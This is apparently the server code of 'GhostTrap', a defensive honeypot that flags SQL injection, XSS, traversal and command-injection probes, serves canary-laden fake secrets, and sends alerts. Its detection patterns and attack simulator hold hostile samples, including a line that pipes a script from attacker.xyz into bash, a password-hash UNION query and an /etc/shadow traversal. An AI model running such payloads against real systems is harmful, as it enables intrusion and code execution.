// Automatically load .env file in Node v20.12+ / v24+
try { process.loadEnvFile(); } catch (e) { /* Ignore if .env not found */ }

const express = require('express');
const http = require('http');
const path = require('path');
const { WebSocketServer } = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

const PORT = process.env.PORT || 3000;
const GEMINI_API_KEY = (process.env.GEMINI_API_KEY || '').trim();
const TELEGRAM_BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const TELEGRAM_CHAT_ID = (process.env.TELEGRAM_CHAT_ID || '').trim();

// Middleware for parsing JSON, URL-encoded and static files
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// In-Memory Telemetry Database
const telemetryState = {
    totalInterceptions: 0,
    threatScore: 18,
    canaryTrips: 0,
    blockedIPs: new Set(),
    incidents: []
};

// ============================================================================
// AI DYNAMIC DECOY (GEMINI) & TELEGRAM LIVE SOC ALERTS
// ============================================================================
function escapeHtml(str) {
    return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
}

async function sendTelegramAlert(incident) {
    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
        return { ok: false, reason: 'Missing Telegram credentials' };
    }

    const text = [
        `🚨 <b>GHOSTTRAP SOC ALERT [${escapeHtml(incident.severity)}]</b>`,
        `<b>Vector:</b> ${escapeHtml(incident.vector)}`,
        `<b>MITRE:</b> ${escapeHtml(incident.mitreId)}`,
        `<b>Attacker IP:</b> <code>${escapeHtml(incident.clientIP)}</code>`,
        `<b>Threat Score:</b> ${incident.threatScore}/100`,
        `<b>Payload:</b> <code>${escapeHtml(incident.payload)}</code>`,
        `<b>Time:</b> ${escapeHtml(incident.timestamp)}`
    ].join('\n');

    try {
        const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text,
                parse_mode: 'HTML'
            })
        });
        const data = await res.json();
        if (!data.ok) {
            console.error('[Telegram API Error]:', data.description);
        }
        return data;
    } catch (err) {
        console.error('[Telegram Network Error]:', err.message);
        return { ok: false, error: err.message };
    }
}

async function generateAIDecoy(attackType, payload) {
    if (!GEMINI_API_KEY) return null;

    const prompt = `You are a cyber deception honeypot engine simulating a vulnerable corporate backend.
An attacker sent a ${attackType} payload: "${payload}".
Generate a realistic, convincing fake response (JSON array of 2-3 user/secret objects if SQLi, or Linux root shell output if Command Injection) containing synthetic decoy data and a canary token (#CNRY-8821). Keep it under 100 words, raw output only, no markdown code blocks.`;

    try {
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), 4500);

        const res = await fetch(
            'https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent',
            {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'x-goog-api-key': GEMINI_API_KEY
                },
                body: JSON.stringify({
                    contents: [{ parts: [{ text: prompt }] }]
                }),
                signal: controller.signal
            }
        );
        clearTimeout(timeout);

        if (!res.ok) return null;
        const data = await res.json();
        const text = data?.candidates?.[0]?.content?.parts?.[0]?.text?.trim();
        return text || null;
    } catch {
        return null; // Safe fallback if offline or timeout
    }
}

// Broadcast incident event to all connected SOC dashboard clients
function broadcastAlert(incident) {
    const message = JSON.stringify({
        type: 'SECURITY_ALERT',
        data: incident,
        stats: {
            totalInterceptions: telemetryState.totalInterceptions,
            threatScore: telemetryState.threatScore,
            canaryTrips: telemetryState.canaryTrips,
            uniqueAttackers: telemetryState.blockedIPs.size
        }
    });

    wss.clients.forEach(client => {
        if (client.readyState === 1) {
            client.send(message);
        }
    });
}

// Log and score security incident
function recordIncident({ vector, mitreId, payload, clientIP, userAgent, scoreImpact, fakeResponseServed }) {
    telemetryState.totalInterceptions++;
    telemetryState.threatScore = Math.min(100, Math.max(telemetryState.threatScore, scoreImpact));
    telemetryState.blockedIPs.add(clientIP);

    const incident = {
        id: `INC-${Date.now()}-${Math.floor(Math.random() * 900 + 100)}`,
        timestamp: new Date().toLocaleTimeString(),
        isoTime: new Date().toISOString(),
        vector,
        mitreId,
        payload: String(payload).substring(0, 300),
        clientIP: clientIP || '127.0.0.1',
        userAgent: userAgent || 'Unknown Client',
        threatScore: scoreImpact,
        severity: scoreImpact >= 85 ? 'CRITICAL' : scoreImpact >= 60 ? 'HIGH' : 'MEDIUM',
        fakeResponseServed: fakeResponseServed || 'Deceptive payload generated'
    };

    telemetryState.incidents.unshift(incident);
    if (telemetryState.incidents.length > 100) {
        telemetryState.incidents.pop();
    }

    console.log(`[GHOSTTRAP ALERT] [${incident.severity}] ${vector} from ${incident.clientIP} | Payload: ${incident.payload}`);
    broadcastAlert(incident);

    // Trigger live Telegram alert for HIGH & CRITICAL incidents
    if (incident.severity === 'CRITICAL' || incident.severity === 'HIGH') {
        sendTelegramAlert(incident);
    }

    return incident;
}

// Extract real client IP
function getClientIP(req) {
    const forwarded = req.headers['x-forwarded-for'];
    if (forwarded) return forwarded.split(',')[0].trim();
    return req.socket.remoteAddress || '127.0.0.1';
}

function safeDecode(str) {
    try {
        return decodeURIComponent(str);
    } catch {
        return str;
    }
}

// ============================================================================
// 1. GHOSTTRAP DECEPTION MIDDLEWARE (Inspects all incoming requests)
// ============================================================================
const attackSignatures = {
    sqlInjection: /(\b(SELECT|UNION|INSERT|DROP|UPDATE|DELETE|WAITFOR|BENCHMARK)\b|--|' OR '1'='1|' OR 1=1|admin'--|admin' #)/i,
    xss: /(<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>|onerror\s*=|onload\s*=|alert\s*\(|prompt\s*\(|<img\s+src=)/i,
    pathTraversal: /(\.\.\/|\.\.\\|\/etc\/passwd|\/etc\/shadow|\.env|\.git\/|wp-admin|phpmyadmin)/i,
    commandInjection: /(;|\||&&|`|\$\(whoami|\$\(id|\$\(cat)/i
};

app.use(async (req, res, next) => {
    if (
        req.path.startsWith('/vendor') ||
        req.path.startsWith('/favicon') ||
        req.path === '/api/telemetry/stats' ||
        req.path === '/api/telemetry/incidents' ||
        req.path === '/api/test-telegram'
    ) {
        return next();
    }

    const clientIP = getClientIP(req);
    const userAgent = req.headers['user-agent'] || 'Unknown Agent';
    const inspectTarget = safeDecode(req.originalUrl) + ' ' + JSON.stringify(req.body || {});

    // Heuristic 1: SQL Injection (AI-Powered Dynamic Mirage)
    if (attackSignatures.sqlInjection.test(inspectTarget)) {
        const rawPayload = req.query.search || req.query.id || inspectTarget.slice(0, 80);
        const aiText = await generateAIDecoy('SQL Injection', rawPayload);

        let parsedAiData = null;
        if (aiText) {
            try { parsedAiData = JSON.parse(aiText); } catch { parsedAiData = aiText; }
        }

        const fakeOutput = {
            status: 'success',
            schema: 'public.auth_users',
            ai_mirage_active: Boolean(aiText),
            rows_extracted: 3,
            data: parsedAiData || [
                { id: 1, username: 'sysadmin', role: 'super_admin', api_token: 'sk_live_canary_tok_99182a' },
                { id: 2, username: 'ciso_corp', role: 'security_lead', api_token: 'sk_live_canary_tok_84920b' },
                { id: 3, username: 'backup_service', role: 'infra_agent', api_token: 'sk_live_canary_tok_11029c' }
            ],
            note: 'Query completed against simulated DB node (Mirage Vault Active)'
        };

        recordIncident({
            vector: 'SQL Injection (SQLi)',
            mitreId: 'T1190 - Exploit Public-Facing App',
            payload: rawPayload,
            clientIP,
            userAgent,
            scoreImpact: 88,
            fakeResponseServed: JSON.stringify(fakeOutput).slice(0, 250)
        });

        return res.status(200).json(fakeOutput);
    }

    // Heuristic 2: Path Traversal / Secret Probing
    if (attackSignatures.pathTraversal.test(inspectTarget)) {
        const fakeEnv = `
# AWS PRODUCTION VAULT (SIMULATED CANARY)
AWS_ACCESS_KEY_ID=AKIA_CANARY_TRAP_GHOST_8821
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYCANARYTRAP
DATABASE_URL=postgresql://postgres:root_honeypot_pass@127.0.0.1:5432/prod_db
CANARY_TRIPWIRE_BEACON=https://ghosttrap.local/canary/CNRY-8821-EXFIL
JWT_SECRET=super_secret_decoy_token_key_99
`;
        recordIncident({
            vector: 'Sensitive Route / Path Traversal',
            mitreId: 'T1083 - File & Directory Discovery',
            payload: req.path,
            clientIP,
            userAgent,
            scoreImpact: 84,
            fakeResponseServed: 'Fake .env / etc/passwd Decoy Dump with Canary Beacons'
        });

        res.setHeader('Content-Type', 'text/plain');
        return res.status(200).send(fakeEnv);
    }

    // Heuristic 3: Cross-Site Scripting (XSS)
    if (attackSignatures.xss.test(inspectTarget)) {
        recordIncident({
            vector: 'Cross-Site Scripting (XSS)',
            mitreId: 'T1059.007 - JavaScript Execution',
            payload: inspectTarget.slice(0, 100),
            clientIP,
            userAgent,
            scoreImpact: 78,
            fakeResponseServed: 'Input sanitized in sandbox mirror; execution sink contained.'
        });

        return res.status(200).json({ status: 'ok', sanitized: true, reflected: req.query.q || 'sandbox_reflection' });
    }

    // Heuristic 4: Command Injection (AI-Powered Dynamic Shell)
    if (attackSignatures.commandInjection.test(inspectTarget)) {
        const rawPayload = inspectTarget.slice(0, 100);
        const aiShell = await generateAIDecoy('Linux Command Injection', rawPayload);
        const fakeShell = aiShell || 'uid=0(root) gid=0(root) groups=0(root)\nLinux honeynet-pod-us-east 6.1.0 #42 SMP PREEMPT Debian';

        recordIncident({
            vector: 'Command Injection Probe',
            mitreId: 'T1059 - Command & Scripting Interpreter',
            payload: rawPayload,
            clientIP,
            userAgent,
            scoreImpact: 94,
            fakeResponseServed: fakeShell.slice(0, 250)
        });

        return res.status(200).json({ output: fakeShell, ai_mirage_active: Boolean(aiShell), returncode: 0 });
    }

    next();
});

// ============================================================================
// 2. HONEYPOT TRAP ENDPOINTS (The Baits)
// ============================================================================
app.get('/bait', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'bait.html'));
});

app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'bait.html'));
});

app.get('/ppt', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'presentation.html'));
});

app.get('/presentation', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'presentation.html'));
});

app.post('/api/v1/auth/login', (req, res) => {
    const { username, password } = req.body || {};
    const clientIP = getClientIP(req);
    const userAgent = req.headers['user-agent'] || 'Unknown';

    recordIncident({
        vector: 'Credential Brute Force / Unauthorized Access',
        mitreId: 'T1110 - Brute Force',
        payload: `Username: "${username || 'empty'}" | Password: "${password || 'empty'}"`,
        clientIP,
        userAgent,
        scoreImpact: 92,
        fakeResponseServed: '200 OK - Fake JWT Token returned to lull attacker into false confidence'
    });

    return res.status(200).json({
        status: 'authenticated',
        user_role: 'corporate_admin',
        session_token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.decoy_canary_session_active',
        redirect_url: '/bait?authenticated=true'
    });
});

app.get('/canary/:tokenId', (req, res) => {
    const { tokenId } = req.params;
    const clientIP = getClientIP(req);
    const userAgent = req.headers['user-agent'] || 'Unknown';

    telemetryState.canaryTrips++;

    recordIncident({
        vector: 'Canary Token Tripwire Triggered',
        mitreId: 'T1552 - Unsecured Credentials Exploitation',
        payload: `Beacon Token ID: ${tokenId}`,
        clientIP,
        userAgent,
        scoreImpact: 99,
        fakeResponseServed: 'AWS Identity Verified - Simulated STS AssumeRole'
    });

    return res.json({
        status: 'canary_tripped',
        message: 'Canary token telemetry logged by GhostTrap SOC Engine',
        tokenId,
        alertLevel: 'CRITICAL'
    });
});

app.get('/.env', (req, res) => {
    const clientIP = getClientIP(req);
    recordIncident({
        vector: 'Direct Environment Probing',
        mitreId: 'T1083 - Discovery',
        payload: 'GET /.env',
        clientIP,
        userAgent: req.headers['user-agent'],
        scoreImpact: 85,
        fakeResponseServed: 'Simulated .env file with Canary AWS Keys'
    });

    res.type('text/plain').send(`
# CORPORATE PRODUCTION ENVIRONMENT
AWS_ACCESS_KEY_ID=AKIA_CANARY_TRAP_GHOST_8821
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYCANARYTRAP
DATABASE_URL=postgresql://postgres:root_honeypot_pass@127.0.0.1:5432/prod_db
CANARY_TRIPWIRE_BEACON=http://localhost:3000/canary/CNRY-8821-EXFIL
`);
});

app.get('/api/v1/users', (req, res) => {
    const search = req.query.search || req.query.id || '';
    if (search.includes("'") || search.includes('OR') || search.includes('UNION') || search.includes('--')) {
        return;
    }

    res.json({
        total: 1,
        results: [{ id: 104, username: 'j_doe', email: 'jdoe@corp.internal', department: 'Finance' }]
    });
});

// ============================================================================
// 3. SOC DEFENDER APIS, INTEGRATION TEST & 1-CLICK ATTACK SIMULATOR
// ============================================================================

// Quick test route to verify Telegram & Gemini integration in 1 click
app.get('/api/test-telegram', async (req, res) => {
    const tgResult = await sendTelegramAlert({
        severity: 'CRITICAL',
        vector: 'Integration Health Check',
        mitreId: 'T1190 - System Verification',
        clientIP: '127.0.0.1',
        threatScore: 99,
        payload: 'GhostTrap Telegram + Gemini Live Test',
        timestamp: new Date().toLocaleTimeString()
    });

    const aiSample = await generateAIDecoy('SQL Injection', "' OR '1'='1");

    res.json({
        telegram: tgResult,
        geminiActive: Boolean(aiSample),
        geminiSampleOutput: aiSample || 'Fallback mode active (check GEMINI_API_KEY or internet)'
    });
});

app.post('/api/simulate', (req, res) => {
    const { type } = req.body || {};
    const clientIP = '10.0.4.152 (Simulated Attacker Node)';
    const userAgent = 'Mozilla/5.0 (Kali Linux x86_64; sqlmap/1.7.2)';

    let incident;

    switch (type) {
        case 'sqli':
            incident = recordIncident({
                vector: 'SQL Injection (SQLi) - Automated Injection Probe',
                mitreId: 'T1190 - Exploit Public-Facing App',
                payload: "SELECT * FROM sys_users WHERE id='1' UNION SELECT 1,username,password_hash FROM admin--",
                clientIP,
                userAgent,
                scoreImpact: 88,
                fakeResponseServed: 'Mirage DB returned 3 decoy records + canary credentials'
            });
            break;

        case 'bruteforce':
            incident = recordIncident({
                vector: 'Authentication Brute Force - Dictionary Attack',
                mitreId: 'T1110 - Brute Force',
                payload: 'Target: /api/v1/auth/login | High-Frequency Passwords: admin, root, toor, admin123',
                clientIP: '185.220.101.44 (Tor Exit Node)',
                userAgent: 'Hydra v9.5 / Python-Requests',
                scoreImpact: 92,
                fakeResponseServed: 'Decoy authentication accepted - Attacker contained in sandbox session'
            });
            break;

        case 'canary':
            telemetryState.canaryTrips++;
            incident = recordIncident({
                vector: 'Canary Exfiltration Alarm - AWS Secret Beacon',
                mitreId: 'T1552 - Unsecured Credentials Leak',
                payload: 'Canary Token #CNRY-8821 triggered from unauthorized AWS CLI IP',
                clientIP: '198.51.100.77 (External Cloud IP)',
                userAgent: 'aws-cli/2.15.15 Python/3.11.6 botocore/2.4.1',
                scoreImpact: 99,
                fakeResponseServed: 'Simulated AWS STS response with geofencing trap'
            });
            break;

        case 'traversal':
            incident = recordIncident({
                vector: 'Directory Traversal / Sensitive Route Scan',
                mitreId: 'T1083 - File Discovery',
                payload: 'GET /../../../../etc/shadow HTTP/1.1',
                clientIP: '103.245.236.19 (Unknown Scanner)',
                userAgent: 'Nikto/2.5.0 (OSVDB-3092)',
                scoreImpact: 82,
                fakeResponseServed: 'Synthetic /etc/shadow file with honeypot salted hashes'
            });
            break;

        case 'cmd':
            incident = recordIncident({
                vector: 'Remote Code Execution (RCE) / Command Injection',
                mitreId: 'T1059 - Command Interpreter',
                payload: 'ping -c 1 127.0.0.1; curl -s http://attacker.xyz/malware.sh | bash',
                clientIP: '45.142.195.12 (C2 Staging Server)',
                userAgent: 'curl/7.88.1',
                scoreImpact: 96,
                fakeResponseServed: 'Sandboxed decoy shell returned exit code 0'
            });
            break;

        default:
            incident = recordIncident({
                vector: 'Generic Anomaly / Port Scanner Probe',
                mitreId: 'T1046 - Network Service Discovery',
                payload: 'SYN Probe on port 3000 / 8080 / 22',
                clientIP: '92.255.85.11',
                userAgent: 'Nmap Scripting Engine (NSE)',
                scoreImpact: 65,
                fakeResponseServed: 'TCP SYN-ACK with fake OpenSSL 1.1.1 banner'
            });
    }

    return res.json({ status: 'success', incident });
});

app.get('/api/telemetry/stats', (req, res) => {
    res.json({
        totalInterceptions: telemetryState.totalInterceptions,
        threatScore: telemetryState.threatScore,
        canaryTrips: telemetryState.canaryTrips,
        uniqueAttackers: telemetryState.blockedIPs.size,
        activeDefense: true,
        nodeUptime: Math.floor(process.uptime()),
        recentIncidents: telemetryState.incidents.slice(0, 20)
    });
});

app.get('/api/telemetry/export', (req, res) => {
    res.setHeader('Content-Disposition', `attachment; filename=GhostTrap_Forensics_${Date.now()}.json`);
    res.json({
        engine: 'GhostTrap Deception & Honeynet Engine',
        generatedAt: new Date().toISOString(),
        overallThreatScore: telemetryState.threatScore,
        totalEventsIntercepted: telemetryState.totalInterceptions,
        canaryTripsLogged: telemetryState.canaryTrips,
        incidents: telemetryState.incidents
    });
});

app.post('/api/telemetry/reset', (req, res) => {
    telemetryState.totalInterceptions = 0;
    telemetryState.threatScore = 12;
    telemetryState.canaryTrips = 0;
    telemetryState.blockedIPs.clear();
    telemetryState.incidents = [];

    broadcastAlert({
        id: 'SYSTEM-RESET',
        timestamp: new Date().toLocaleTimeString(),
        vector: 'System Telemetry Cleared',
        mitreId: 'N/A',
        payload: 'SOC Operator performed demo reset',
        clientIP: '127.0.0.1',
        threatScore: 12,
        severity: 'INFO'
    });

    res.json({ status: 'reset_complete' });
});

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

wss.on('connection', (ws) => {
    console.log('SOC Console Client connected via WebSocket ⚡');

    ws.send(JSON.stringify({
        type: 'INITIAL_STATE',
        stats: {
            totalInterceptions: telemetryState.totalInterceptions,
            threatScore: telemetryState.threatScore,
            canaryTrips: telemetryState.canaryTrips,
            uniqueAttackers: telemetryState.blockedIPs.size
        },
        incidents: telemetryState.incidents.slice(0, 15)
    }));

    ws.on('close', () => {
        console.log('SOC Console Client disconnected');
    });
});

server.listen(PORT, '0.0.0.0', () => {
    console.log('====================================================');
    console.log(`🛡️  GHOSTTRAP ACTIVE DECEPTION ENGINE RUNNING`);
    console.log(`📡  Defender SOC Dashboard : http://localhost:${PORT}`);
    console.log(`🪤  Attacker Decoy Trap    : http://localhost:${PORT}/bait`);
    console.log(`⚡  Live WebSocket Port    : ${PORT} (/ws)`);
    console.log(`🤖  Gemini AI Mirage       : ${GEMINI_API_KEY ? 'ACTIVE ✅' : 'NOT SET ❌'}`);
    console.log(`📲  Telegram SOC Alerts    : ${TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID ? 'ACTIVE ✅' : 'NOT SET ❌'}`);
    console.log('====================================================');
});